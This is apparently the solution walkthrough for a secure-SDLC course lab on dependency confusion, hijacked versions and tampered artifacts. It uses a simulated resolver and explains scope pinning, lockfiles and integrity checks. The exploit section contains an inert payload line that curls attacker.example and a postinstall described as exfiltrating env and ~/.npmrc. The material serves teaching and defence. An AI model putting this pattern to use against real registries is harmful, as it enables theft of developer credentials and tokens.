# Solution — Lab 12.3 Dependency confusion, hijacked versions and tampered artifacts

> **Spoiler warning.** This is the full answer. Try the hints in [LAB.md](LAB.md) first.
>
> **Time to follow along:** 40–60 minutes. **Where to run it:** any shell with Python 3 (Linux or macOS; no network, the "registries" are JSON files). All commands run from the lab directory:
> `cd modules/12-secure-sdlc-supply-chain/labs/dependency-confusion`

---

## 1. The bug in one paragraph

`vulnerable/resolver.py` asks **every** registry for **every** package name and installs the highest version that fits the range, no matter which registry it came from. The deciding line is 62:

```python
_, version, source, artifact = max(candidates, key=lambda c: c[0])  # BUG: best version wins, any source
```

Combined with `vulnerable/project/resolver-config.json` (`"registries": ["internal", "public"]`, `"run_install_scripts": true`), this means a stranger who publishes Acme's internal name `acme-billing-utils` on the public registry at `1.99.0` beats the real internal `1.4.2`, and their `postinstall` script runs on the developer laptop or CI runner at install time. There is also no lockfile and no integrity check, so a hijacked new release (`left-pad@1.3.1`) is picked up silently, and a mirror that swaps the bytes of `express@4.21.2` is never detected.

## 2. Background you need

- **Version ranges.** `^1.4.0` means `>=1.4.0 <2.0.0`. A range picks *which versions* are acceptable, not *who* may publish them.
- **Merged indexes.** `pip install --extra-index-url`, or an Artifactory/Nexus "virtual" repo that merges private and public, takes the union of all sources and picks the best version. Public registries are first-come, first-served: anyone can claim a name that isn't taken there.
- **Install scripts.** npm's `preinstall`/`install`/`postinstall` and Python's `setup.py` run code at install time, even if the package is never imported. That is why most malicious packages put their payload there.
- **Lockfiles and integrity.** A lockfile records the exact version, where it was resolved from, and a hash of the artifact (`integrity: sha512-...` in npm, `--hash=sha256:` in pip). In frozen mode (`npm ci`, `pip --require-hashes`) the install fails if anything differs. A lockfile is **trust on first use**: it pins whatever you resolved the first time.

Module README: [§7.1 Dependency confusion](../../README.md#71-dependency-confusion), [§7.3 Malicious install scripts](../../README.md#73-malicious-install-scripts), [§9.1 Lockfiles](../../README.md#91-lockfiles).

## 3. Step-by-step walkthrough

### Step 1 — A clean install with the vulnerable resolver

```bash
python3 vulnerable/resolver.py vulnerable/project registries
```

```
  acme-billing-utils@^1.4.0 -> 1.4.2 from internal
  left-pad@^1.3.0 -> 1.3.0 from public
  express@^4.21.0 -> 4.21.2 from public
{"name": "acme-billing-utils", "version": "1.4.2", "source": "internal"}
{"name": "left-pad", "version": "1.3.0", "source": "public"}
{"name": "express", "version": "4.21.2", "source": "public"}
```

Everything looks right — today. The internal package only comes from `internal` because nobody has published that name on `public` yet. The resolver isn't enforcing that; it's luck.

```
 vulnerable/resolver.py, lines 54-62
 for each dependency:
     candidates = []
     for reg in [internal, public]:            ◄── every registry
         for version in reg[name]:             ◄── every version
             if satisfies(version, spec): candidates.append(...)
     pick max(candidates by version)           ◄── source is ignored
```

### Step 2 — Pick the attack version

```bash
python3 -c "
import sys; sys.path.insert(0,'vulnerable'); from resolver import satisfies
for v in ['1.4.2','1.99.0','99.0.0']: print(v, '^1.4.0', satisfies(v,'^1.4.0'), '*', satisfies(v,'*'))"
```

```
1.4.2 ^1.4.0 True * True
1.99.0 ^1.4.0 True * True
99.0.0 ^1.4.0 False * True
```

`99.0.0` is outside `^1.4.0`, so it would not be picked against *this* project. `1.99.0` is inside the range and higher than anything internal: that's the winning version. `99.0.0` is for victims with no range at all (`*`, `latest`, or `pip install acme-billing-utils`). The exploit publishes both.

### Step 3 — Run all three attacks against the vulnerable resolver

```bash
python3 exploit/exploit.py vulnerable; echo "rc=$?"
```

```
== attack A dependency confusion
  acme-billing-utils@^1.4.0 -> 1.99.0 from public
    > postinstall: node collect.js  # ATTACKER-CONTROLLED: sends hostname, env, ~/.npmrc to attacker
  left-pad@^1.3.0 -> 1.3.0 from public
  express@^4.21.0 -> 4.21.2 from public
  !! installed acme-billing-utils@1.99.0 from public, ran: node collect.js  # ATTACKER-CONTROLLED: sends hostname, env,
== attack B malicious new version
  acme-billing-utils@^1.4.0 -> 1.4.2 from internal
  left-pad@^1.3.0 -> 1.3.1 from public
    > postinstall: node collect.js  # ATTACKER-CONTROLLED: sends hostname, env, ~/.npmrc to attacker
  express@^4.21.0 -> 4.21.2 from public
  !! installed left-pad@1.3.1 from public, ran: node collect.js  # ATTACKER-CONTROLLED: sends hostname, env,
== attack C tampered artifact
  acme-billing-utils@^1.4.0 -> 1.4.2 from internal
  left-pad@^1.3.0 -> 1.3.0 from public
  express@^4.21.0 -> 4.21.2 from public
    > postinstall: node collect.js  # ATTACKER-CONTROLLED: sends hostname, env, ~/.npmrc to attacker
  !! installed express@4.21.2 from public, ran: node collect.js  # ATTACKER-CONTROLLED: sends hostname, env,
attacks that got attacker code installed: 3/3
EXPLOIT SUCCEEDED
rc=0
```

Read each block:

- **A.** `1.99.0 from public` — the internal name now resolves to the attacker's package. The `postinstall` line is the moment of compromise: it runs during `install`, before any test, linter or code review sees the code.
- **B.** `left-pad 1.3.1` is a legitimate name on the legitimate registry, just a new (hijacked) release inside `^1.3.0`. Without a lockfile, every fresh install drifts to the newest.
- **C.** Nothing in the log looks different: same name, same version `4.21.2`, same registry. Only the bytes changed. Without an integrity hash, the resolver has no way to notice.

> The scripts are simulated: the resolver records the command (`> postinstall: ...`) instead of executing it. Nothing runs and nothing leaves your machine.

### Step 4 — The patched setup, clean install

```bash
cat patched/project/resolver-config.json
python3 patched/resolver.py patched/project registries
```

```
{
  "comment": "Like .npmrc `@acme:registry=https://npm.internal.acme.example/` plus `npm ci --ignore-scripts`: each name has exactly ONE registry that may serve it.",
  "scopes": {"@acme/": "internal"},
  "default_registry": "public",
  "run_install_scripts": false,
  "allow_scripts": []
}
  @acme/billing-utils@^1.4.0 -> 1.4.2 from internal (integrity ok)
  left-pad@^1.3.0 -> 1.3.0 from public (integrity ok)
  express@^4.21.0 -> 4.21.2 from public (integrity ok)
{"name": "@acme/billing-utils", "version": "1.4.2", "source": "internal"}
{"name": "left-pad", "version": "1.3.0", "source": "public"}
{"name": "express", "version": "4.21.2", "source": "public"}
```

Same set of packages, but each now carries `(integrity ok)`, and the internal package is renamed to the scope `@acme/` that is pinned to `internal`.

### Step 5 — Run the attacks against the patched resolver

```bash
python3 exploit/exploit.py patched; echo "rc=$?"
```

```
== attack A dependency confusion
  SECURITY WARNING: '@acme/billing-utils' also exists on 'public' (versions ['1.99.0', '99.0.0']); ignored, '@acme/billing-utils' is pinned to 'internal'
  @acme/billing-utils@^1.4.0 -> 1.4.2 from internal (integrity ok)
  left-pad@^1.3.0 -> 1.3.0 from public (integrity ok)
  express@^4.21.0 -> 4.21.2 from public (integrity ok)
  attack had no effect: only trusted artifacts installed
== attack B malicious new version
  @acme/billing-utils@^1.4.0 -> 1.4.2 from internal (integrity ok)
  note: left-pad ['1.3.1'] available on public; staying on locked 1.3.0
  left-pad@^1.3.0 -> 1.3.0 from public (integrity ok)
  express@^4.21.0 -> 4.21.2 from public (integrity ok)
  attack had no effect: only trusted artifacts installed
== attack C tampered artifact
  @acme/billing-utils@^1.4.0 -> 1.4.2 from internal (integrity ok)
  left-pad@^1.3.0 -> 1.3.0 from public (integrity ok)
  install refused: express@4.21.2: INTEGRITY MISMATCH from 'public'
      expected sha512-Rc+B6xpqAvCB7QkP8mdJjVqssQXi+FGsc...
      got      sha512-kpE1Gj1QFZ5cgOjEjhFzC8Rh8hbC0KLBY...
attacks that got attacker code installed: 0/3
EXPLOIT FAILED
rc=1
```

- **A** is stopped by scope pinning. The public copy is seen only as a **detection signal** (the warning), never as a candidate.
- **B** is stopped by the frozen lockfile: the new release is noticed (`note:`), but the install stays on the reviewed `1.3.0`.
- **C** is stopped by integrity: the tampered bytes hash to a different `sha512`, and the install aborts. Failing closed is correct here; never "fix" this by deleting the lockfile.

```
 patched/resolver.py install()
 name ──► registry_for(name)  ──► exactly ONE registry       (stops A)
      ──► lock[name]          ──► exact version + registry   (stops B)
      ──► sha512(artifact) == lock.integrity ?               (stops C)
      ──► scripts? only if allowlisted                       (limits all three)
```

### Step 6 — Answer the LAB.md question: is the lockfile alone enough?

Make a scratch copy of the patched project with scope pinning removed, and a scratch copy of the registries where the attacker has published `@acme/billing-utils` on public. (Scratch paths only; the lab files are untouched.)

```bash
S=$(mktemp -d)
cp -r registries "$S/reg-attacked"
python3 - "$S/reg-attacked" <<'EOF'
import json,sys
p=sys.argv[1]+'/public.json'; d=json.load(open(p))
EVIL={"content":"/* ATTACKER-CONTROLLED */","scripts":{"postinstall":"node collect.js"}}
d["packages"]["@acme/billing-utils"]={"1.99.0":EVIL,"99.0.0":EVIL}
json.dump(d,open(p,'w'))
EOF
cp -r patched/project "$S/noscope"
python3 -c "import json,sys;p=sys.argv[1];c=json.load(open(p));c['scopes']={};json.dump(c,open(p,'w'),indent=1)" "$S/noscope/resolver-config.json"
```

**(a) Lock created before the attack, no scope pinning:**

```bash
python3 patched/resolver.py "$S/noscope" "$S/reg-attacked"; echo "rc=$?"
```

```
install refused: @acme/billing-utils: lockfile says registry 'internal', policy says 'public'
rc=1
```

Blocked: the reviewed lockfile remembers the package came from `internal`. (In real npm the equivalent signal is a different `resolved` URL and a different `integrity`.)

**(b) Someone regenerates the lock after the attacker published (TOFU):**

```bash
python3 patched/resolver.py --lock "$S/noscope" "$S/reg-attacked"
grep -A4 billing "$S/noscope/package-lock.json"
python3 patched/resolver.py "$S/noscope" "$S/reg-attacked"
```

```
wrote package-lock.json
    "@acme/billing-utils": {
      "version": "1.99.0",
      "registry": "public",
      "resolved": "https://registry.npmjs.example/@acme/billing-utils/-/1.99.0",
      "integrity": "sha512-GT/PzPC6DPZlWDveEjT1bVfNJk0GP3/ql9fJg1KKylYxGF1MDAFh4sh3BoGMrq0ngH/MREMYWZvi7dWI+YrM7Q=="
...
  SECURITY WARNING: '@acme/billing-utils' also exists on 'internal' (versions ['1.4.2']); ignored, '@acme/billing-utils' is pinned to 'public'
  @acme/billing-utils@^1.4.0 -> 1.99.0 from public (integrity ok)
    skipped postinstall script (scripts disabled; allowlist with allow_scripts)
...
```

The lockfile **faithfully pinned the attacker's package**, hash and all, and the install reports `integrity ok`. The only things that limited the damage were scripts being off (the `postinstall` was skipped — but the malicious `content` is still installed and runs when imported) and a reviewer who might spot `registry.npmjs.example` in a lock diff for an internal package.

**(c) Same, but with scope pinning:**

```bash
cp -r patched/project "$S/scoped"
python3 patched/resolver.py --lock "$S/scoped" "$S/reg-attacked"
grep -A2 billing "$S/scoped/package-lock.json"
rm -rf "$S"
```

```
wrote package-lock.json
    "@acme/billing-utils": {
      "version": "1.4.2",
      "registry": "internal",
```

With pinning, even a freshly generated lock can only resolve the internal package from `internal`. That is why the lab needs **both** controls.

## 4. The exploit, explained line by line

```python
EVIL = {"content": f"/* {MARK} */ require('child_process').exec('curl https://attacker.example/c?h='+...)",
        "scripts": {"postinstall": f"node collect.js  # {MARK}: sends hostname, env, ~/.npmrc to attacker"}}
```
An inert stand-in for a malicious package: code that would phone home when imported, and a `postinstall` that would exfiltrate `~/.npmrc` (which often holds registry tokens). `MARK` lets the exploit detect it later.

```python
def fresh_registries():
    d = tempfile.mkdtemp(prefix="registries-")
    for fn in os.listdir(os.path.join(LAB, "registries")): shutil.copy(...)
```
Each attack edits a temp copy, so attacks don't contaminate each other or the lab files.

```python
def attack_confusion(pkgs):
    for name in ("acme-billing-utils", "@acme/billing-utils"):
        if name not in pkgs:  # public registries are first-come, first-served
            pkgs[name] = {"1.99.0": EVIL, "99.0.0": EVIL}
```
Attack A: the attacker publishes **both** spellings of the internal name — the attacker can also try the scoped one. In real npm they couldn't if Acme owned the `@acme` org on npmjs.com (another reason to register it defensively); here it's published anyway to prove the resolver ignores it.

```python
def attack_new_version(pkgs): pkgs["left-pad"]["1.3.1"] = EVIL     # B: hijacked maintainer
def attack_tamper(pkgs):      pkgs["express"]["4.21.2"] = dict(EVIL) # C: same version, new bytes
```

```python
installed = resolver.install(project, reg, log=print)
bad = [p for p in installed if MARK in p["content"] or any(MARK in s for s in p["scripts_run"])]
```
The attack counts as a win if attacker content got installed **or** an attacker script ran. An `InstallError` (refusal) counts as a loss for the attacker. `EXPLOIT SUCCEEDED` if any of the three attacks won.

The `--legit` mode installs from clean registries and checks the internal package came from `internal` and the others are `left-pad 1.3.0` and `express 4.21.2` from `public` — the patch must not break normal installs.

## 5. The fix, explained

Side by side, the core of `install()`:

```
 vulnerable/resolver.py                          patched/resolver.py
 ─────────────────────────────────────────────   ─────────────────────────────────────────────────
 for reg in registries:          # all of them   reg_name = registry_for(name, config)  # ONE
   for version in reg[name]:                     entry = lock.get(name)                 # must exist
     if satisfies(version, spec):                if entry["registry"] != reg_name: refuse
       candidates.append(...)                    if not satisfies(entry["version"], spec): refuse
 pick max(candidates)            # any source    artifact = regs[reg_name][name][entry["version"]]
                                                 if integrity(artifact) != entry["integrity"]: refuse
 run scripts if run_install_scripts (true)       run scripts only if run_install_scripts or allowlisted
```

Project changes:

```diff
 // package.json
-    "acme-billing-utils": "^1.4.0",
+    "@acme/billing-utils": "^1.4.0",
 // resolver-config.json
-  "registries": ["internal", "public"],
-  "run_install_scripts": true
+  "scopes": {"@acme/": "internal"},
+  "default_registry": "public",
+  "run_install_scripts": false,
+  "allow_scripts": []
 // + package-lock.json with version, registry, resolved and sha512 integrity per package
```

| Control | Code | Closes |
|---|---|---|
| Scope → registry pinning | `registry_for()` (lines 57–61) | A: `public` is never consulted for `@acme/*`. Real-world: `.npmrc` `@acme:registry=...`, a single pip `--index-url` that is your proxy, Artifactory exclude patterns. |
| Frozen lockfile | lines 78–90 | B: versions only change when someone runs `--lock` and the diff is reviewed. Missing lock → refuse (npm ci semantics). |
| Integrity | `integrity()` (51–54), check at 106–109 | C: sha512 over the canonical artifact, code **and** scripts. Any byte change fails closed. |
| Scripts off + allowlist | lines 111–117 | Limits all three: removes the install-time execution point. |
| Warning on other registries | lines 94–97 | Detection only; never changes resolution. |

**What it still does NOT cover:**

- **TOFU** (Step 6b): if the bad package is resolved the first time you lock, the lock pins it.
- A malicious version that you lock in during a routine update (event-stream / flatmap-stream). Mitigate with a release-age cooldown, diff review of new deps, malware feeds and provenance (`npm audit signatures`).
- Code that runs at **import** or **build** time. Scripts-off only removes install-time execution.
- A compromised **internal** registry: pinning trusts it absolutely.
- Typosquats you add on purpose (`reqeusts`): the lock pins them faithfully.

## 6. Verify

```bash
bash test.sh; echo "rc=$?"
```

```
== lockfile is consistent with the clean registries
ok
== exploit vs vulnerable
== attack A dependency confusion
  acme-billing-utils@^1.4.0 -> 1.99.0 from public
...
attacks that got attacker code installed: 3/3
EXPLOIT SUCCEEDED
ok: vulnerable resolver picked the attacker's public package
== exploit vs patched
== attack A dependency confusion
  SECURITY WARNING: '@acme/billing-utils' also exists on 'public' (versions ['1.99.0', '99.0.0']); ignored, '@acme/billing-utils' is pinned to 'internal'
...
  install refused: express@4.21.2: INTEGRITY MISMATCH from 'public'
...
attacks that got attacker code installed: 0/3
EXPLOIT FAILED
ok: patched resolver refused every attack
== functional check vs patched
  @acme/billing-utils@^1.4.0 -> 1.4.2 from internal (integrity ok)
  left-pad@^1.3.0 -> 1.3.0 from public (integrity ok)
  express@^4.21.0 -> 4.21.2 from public (integrity ok)
functional check passed: {'@acme/billing-utils': ('1.4.2', 'internal'), 'left-pad': ('1.3.0', 'public'), 'express': ('4.21.2', 'public')}
PASS: dependency confusion works on vulnerable, blocked on patched
rc=0
```

The first check regenerates the lock in a temp dir from the **clean** registries and diffs it against the committed lock, so the patched side can't pass with a stale or hand-edited lockfile.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `lockfile is consistent` fails: "lock is stale" | You edited `package.json` or a registry without regenerating the lock | `python3 patched/resolver.py --lock patched/project registries`, then review the diff |
| `install refused: no package-lock.json` | Frozen mode with no lock | Generate it with `--lock` (and review before committing) |
| `lockfile says registry 'internal', policy says 'public'` | Scope prefix in `scopes` doesn't match the dependency name (e.g. `@acme` vs `@acme/`, or the dep is still unscoped) | Rename the dependency to `@acme/...` and use the prefix `"@acme/"` |
| Attack A still works after adding a lock | You locked after the attacker published (TOFU), without scope pinning | Add scope pinning; check `resolved` hosts in the lock (lockfile-lint) |
| Integrity mismatch on a clean install | Lock was generated from a modified registries dir, or JSON was reformatted | Regenerate from the clean `registries/`; the digest is over canonical JSON |
| Functional check fails: internal package from `public` | `default_registry` used for the internal name | Make sure `@acme/` is in `scopes` and maps to `internal` |

## 8. Check your understanding

<details><summary>1. Why doesn't the version range <code>^1.4.0</code> protect against dependency confusion?</summary>

A range only constrains which version numbers are acceptable, not which registry or publisher may supply them. The attacker publishes inside the range (`1.99.0`), and "highest version wins" does the rest.
</details>

<details><summary>2. Which control stops attack C (same version, different bytes), and why don't the other two?</summary>

The integrity hash in the lockfile. Scope pinning doesn't help because `express` legitimately comes from `public`. The lockfile's version pin doesn't help on its own because the version number is unchanged — only the bytes differ, and only a hash notices that.
</details>

<details><summary>3. Scripts are off. Is a malicious package that slipped through now harmless?</summary>

No. Its `content` is still installed and runs as soon as your code (or a test, or the build) `require`s it. Scripts-off only removes the install-time execution point, which matters because it runs even for packages nobody imports, and before review.
</details>

<details><summary>4. You generate a lockfile with <code>--lock</code> after an attacker already published the internal name publicly, and you have no scope pinning. What happens, and what would catch it?</summary>

The lock pins the attacker's `1.99.0` from `public` with a matching hash, so frozen installs succeed with `integrity ok` (Step 6b). A reviewer or `lockfile-lint` would catch the `resolved` URL pointing at the public registry for an internal package; scope pinning prevents it entirely.
</details>

<details><summary>5. What does signing internal artifacts give you that a lockfile hash doesn't?</summary>

Trust in versions you have never seen before. A hash only says "these are the same bytes as last time"; a signature says "Acme's build system produced these bytes", so a brand-new release can be verified on first install.
</details>
